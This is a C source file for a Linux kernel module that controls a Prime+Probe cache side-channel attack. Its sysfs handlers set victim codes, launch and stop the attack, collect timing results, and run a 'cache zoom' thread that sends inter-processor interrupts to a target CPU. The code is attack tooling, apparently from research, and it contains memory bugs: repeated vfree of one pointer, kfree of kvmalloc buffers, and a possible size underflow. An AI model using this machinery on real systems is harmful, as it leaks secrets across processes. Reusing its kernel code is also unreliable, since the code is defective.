#include "pp_module.h"
#include <linux/mm.h>
#include <asm-generic/io.h>
#include <linux/vmalloc.h>
void stop_attack(struct pp_module_s * ptr);
void init_attack(struct pp_module_s* ptr);
void start_attack(struct pp_module_s* ptr);

uint64_t deduce_id(int j,PpPrime_t** prime_set_list ,size_t prime_set_size){
    size_t vic_index=j%prime_set_size;
    return prime_set_list[vic_index]->id;
}


ssize_t pp_init_victim_show(struct kobject *kobj, 
                               sys_attribute_t *attr, char *buf)
{ 
    struct pp_module_s* ptr=attr->param;
    //size_t str_len=ptr->victim_count*10;
    int len=0;
    for(size_t i=0;i<ptr->victims_count;i++){
        len+=sprintf(buf+len,"%s,",ptr->victims_codes[i]);
    }
    return len;
} 
ssize_t pp_init_victim_store(struct kobject *kobj, 
                               sys_attribute_t *attr,const char *buf,size_t len)
{ 
    struct pp_module_s* ptr=attr->param;
    int r=0;char* buf_null=NULL;
    char* str_ptr,*new_str_ptr;
    int arg_cnt=0;size_t comma_cnt=0;
    if(len<1){
        return len;
    }
    buf_null=kvmalloc(len+1,0);
    memcpy(buf_null,buf,len);
    buf_null[len]='\0';

    //reseting victim tab
    if(ptr->victims_codes!=NULL){
        for(size_t i=0;i<ptr->victims_count;i++){
            vfree(ptr->victims_codes);
        }
        kfree(ptr->victims_codes);
    }


    str_ptr=buf_null;
    
    //counting "'"
    while(*str_ptr!='\0'){
        if(*str_ptr==','){
            comma_cnt++;
        }
        str_ptr++;
    }
    //initalizing victim tab
    ptr->victims_count=comma_cnt+1;
    ptr->victims_codes=kmalloc(sizeof(size_t)*ptr->victims_count,0);

    str_ptr=buf_null;
    new_str_ptr=buf_null;
    while(str_ptr!=NULL){
        strsep(&new_str_ptr,",");
        ptr->victims_codes[arg_cnt]=vmalloc(strlen(str_ptr)+1);
        strcpy( ptr->victims_codes[arg_cnt],str_ptr);
        //r=kstrtoul(str_ptr,16,&ptr->victims[arg_cnt]);
        arg_cnt++;
        str_ptr=new_str_ptr;
    }
    kfree(buf_null);
    init_attack(ptr);
    return len;
} 




ssize_t pp_launch_show(struct kobject *kobj, 
                               sys_attribute_t *attr, char *buf)
{ 
    struct pp_module_s* ptr=attr->param;
    return sprintf(buf, "%i\n", ptr->attack_status);
} 

ssize_t pp_launch_store(struct kobject *kobj, 
                               sys_attribute_t *attr,const char *buf,size_t len)
{ 
    struct pp_module_s* ptr=attr->param;
    if(len<1){
        return len;
    }
    //Starting attack
    start_attack(ptr);
    return len;
} 


//Initalize result vector 
ssize_t pp_init_result_vec_show(struct kobject *kobj, 
                               sys_attribute_t *attr, char *buf)
{ 
    struct pp_module_s* ptr=attr->param;
    return sprintf(buf, "%li",  ptr->result_count);
} 


void* pp_alloc_uncache(size_t size);
void pp_alloc_free(void* ptr);
ssize_t pp_init_result_vec_store(struct kobject *kobj, 
                               sys_attribute_t *attr,const char *buf,size_t len)
{ 
    struct pp_module_s* ptr=attr->param;
    int r=0;char* buf_null=NULL; size_t vec_size=0;
    if(len<1){
        return len;
    }
    //reseting result vec
    if(ptr->result_vector){
        pp_alloc_free(ptr->result_vector);
    }
    ptr->result_vector=NULL;
   
    buf_null=kvmalloc(len+1,0);
    memcpy(buf_null,buf,len);
    buf_null[len]='\0';
    r=kstrtoul(buf_null,0,&vec_size);
    
    size_t alloc_size=sizeof(PpFullResult_t)*vec_size;
    ptr->result_vector=pp_alloc_uncache(alloc_size);
    


    printk(KERN_INFO "PP_KERN_MODULE: init result vec size=%li -> @%lx\n",vec_size,(size_t)ptr->result_vector);
    ptr->result_count=vec_size;
    ptr->final_result_entry=0;
    ptr->pending_result_entry=0;
    kvfree(buf_null);
    return len;
} 
 void output_message_function(PpFullResult_t* res_array,size_t last_i);
//extracting result vector
ssize_t pp_get_result_vec_show(struct kobject *kobj, 
                               sys_attribute_t *attr, char *buf)
{ 
    struct pp_module_s* ptr=attr->param;size_t len;
    PpFullResult_t* out_entry;
    //stopping attack if we are not in a full table state
    if(ptr->attack_status!=PP_ATTACK_TABLE_FULL &&
        ptr->attack_status!=PP_ATTACK_HIGHJACKED_TABLE_FULL
    )
        stop_attack(ptr);
    if(ptr->pending_result_entry==0){
        output_message_function(ptr->result_vector,ptr->final_result_entry);
    }
    //printk(KERN_INFO "PP_KERN_MODULE: extracting result:%lu\n",ptr->pending_result_entry);
    if(ptr->pending_result_entry>=ptr->final_result_entry){
        buf[0]='\0';
        //reseting
        ptr->pending_result_entry=0;
        ptr->final_result_entry=0;
        if(ptr->attack_status==PP_ATTACK_HIGHJACKED_TABLE_FULL){
            ptr->attack_status=PP_ATTACK_HIGHJACKED;
        }else if(ptr->attack_status==PP_ATTACK_TABLE_FULL) {
            ptr->attack_status=PP_ATTACK_WORKING;
        }
        return 1;//finished
    }
    //new entry
    out_entry=&ptr->result_vector[ptr->pending_result_entry];
    len=PpFullResult_to_string(out_entry,
    deduce_id(ptr->pending_result_entry,ptr->prime_sets,ptr->prime_count),
    ptr->pending_result_entry,buf,200);
    buf[len]='\0';
    ptr->pending_result_entry++;
    //printk(KERN_INFO "PP_KERN_MODULE: res=%s\n",buf);
    return len+1;
} 



ssize_t pp_get_result_vec_store(struct kobject *kobj, 
                               sys_attribute_t *attr,const char *buf,size_t len)
{ 
    struct pp_module_s* ptr=attr->param;
    //int r=0;char* buf_null=NULL;
    stop_attack(ptr);
    if(len<1){
        return len;
    }
    return len;
} 


ssize_t pp_get_result_vec_all_store(struct kobject *kobj, 
                               sys_attribute_t *attr,const char *buf,size_t len)
{ 
    //storing buffer size
    struct pp_module_s* ptr=attr->param;
    int r=0;char* buf_null=NULL;
    size_t get_result_vec_all_buff_size;
    buf_null=kvmalloc(len+1,0);
    memcpy(buf_null,buf,len);
    buf_null[len]='\0';
    r=kstrtoul(buf_null,0,&get_result_vec_all_buff_size);
    kfree(buf_null);
    stop_attack(ptr);

    ptr->get_result_vec_all_buff_size=(get_result_vec_all_buff_size);
    if(len<1){
        return len;
    }
    return len;
} 
ssize_t pp_get_result_vec_all_show(struct kobject *kobj, 
                               sys_attribute_t *attr, char *buf)
{ 
    struct pp_module_s* ptr=attr->param;size_t len;
    PpFullResult_t* out_entry;

    //stopping attack if we are not in a full table state
    if(ptr->attack_status!=PP_ATTACK_TABLE_FULL &&
        ptr->attack_status!=PP_ATTACK_HIGHJACKED_TABLE_FULL
    )
        stop_attack(ptr);
    if(ptr->pending_result_entry==0){
        output_message_function(ptr->result_vector,ptr->final_result_entry);
    }
    if(ptr->pending_result_entry>=ptr->final_result_entry){
        buf[0]='\0';
        //reseting
        ptr->pending_result_entry=0;
        ptr->final_result_entry=0;
        if(ptr->attack_status==PP_ATTACK_HIGHJACKED_TABLE_FULL){
            ptr->attack_status=PP_ATTACK_HIGHJACKED;
        }else if(ptr->attack_status==PP_ATTACK_TABLE_FULL) {
            ptr->attack_status=PP_ATTACK_WORKING;
        }
        return 1;//finished
    }
    //don't progress if not defined
    if(ptr->get_result_vec_all_buff_size==0){
        strncpy(buf,"ERR",4);
        printk(KERN_INFO "PP_KERN_MODULE: Error get_result_vec_all_buff_size not defined\n");
        return 4;
    }
    size_t i=0;
    
    size_t buf_len=ptr->get_result_vec_all_buff_size;
    //can't be bigger than PAGE_SIZE (per show function doc)
    if(buf_len>PAGE_SIZE){
        buf_len=PAGE_SIZE;
    }
    //printk(KERN_INFO "PP_KERN_MODULE: output result vec[%li] all: buff:%lx ,size:%li\n",ptr->pending_result_entry,(size_t)buf,ptr->get_result_vec_all_buff_size);
    //new entrieS
    while(i<(buf_len-200)){
        out_entry=&ptr->result_vector[ptr->pending_result_entry];
        len=PpFullResult_to_string(out_entry,
            deduce_id(ptr->pending_result_entry,ptr->prime_sets,ptr->prime_count),
            ptr->pending_result_entry,&buf[i],200);
        
        i+=len;
        ptr->pending_result_entry++;
        if(ptr->pending_result_entry>=ptr->final_result_entry){
            break;
        }
    }
    //printk(KERN_INFO "PP_KERN_MODULE: last out_entry[%li] finished at buf[%li]\n",ptr->pending_result_entry,i);
    if(ptr->get_result_vec_all_buff_size>PAGE_SIZE){
        ptr->get_result_vec_all_buff_size-=PAGE_SIZE;
    }else{
        ptr->get_result_vec_all_buff_size=0;
    }
    buf[i]='\0';
    return i+1;
}

//CZOOM

void start_czoom_thread(struct pp_module_s* ptr);
void stop_czoom_thread(struct pp_module_s* ptr);
ssize_t pp_czoom_launch_show(struct kobject *kobj, 
                               sys_attribute_t *attr, char *buf)
{ 
    struct pp_module_s* ptr=attr->param;
    return sprintf(buf, "%i",  ptr->czoom_status);
} 

//launch a "cache zoom"-inspired thread that sends IPI to indicated CPU
//write "target_cpu,running_cpu" to start the thread
//write "" to stop the thread
//read give the current status of the czoom thread

ssize_t pp_czoom_launch_store(struct kobject *kobj, 
                               sys_attribute_t *attr,const char *buf,size_t len)
{ 
    struct pp_module_s* ptr=attr->param;
    int r=0;char* buf_null=NULL;
    char* str_ptr,*new_str_ptr;
    int arg_cnt=0;size_t str_len=0;
    if(len<1){
        stop_czoom_thread(ptr);
        return len;
    }
    buf_null=kvmalloc(len+1,0);
    memcpy(buf_null,buf,len);
    buf_null[len]='\0';
    str_ptr=buf_null;
    new_str_ptr=buf_null;
    while(str_ptr!=NULL){
        strsep(&new_str_ptr,",");
        switch (arg_cnt)
        {
        case 0://first argument: target cpu
            r=kstrtoint(str_ptr,0,&ptr->czoom_config.target_cpu);
            break;
        case 1://second argument: running cpu
            r=kstrtoint(str_ptr,0,&ptr->czoom_config.running_cpu);
            break;
        case 2://third argument: delay
            r=kstrtoul(str_ptr,0,&ptr->czoom_config.delay);
            break;
        case 3://fourth argument: smcc_hj_period
            r=kstrtoint(str_ptr,0,&ptr->czoom_config.smcc_hj_period);
            break;
        default:
            break;
        }
        arg_cnt++;
        str_ptr=new_str_ptr;
    }
    start_czoom_thread(ptr);
    return len;
} 
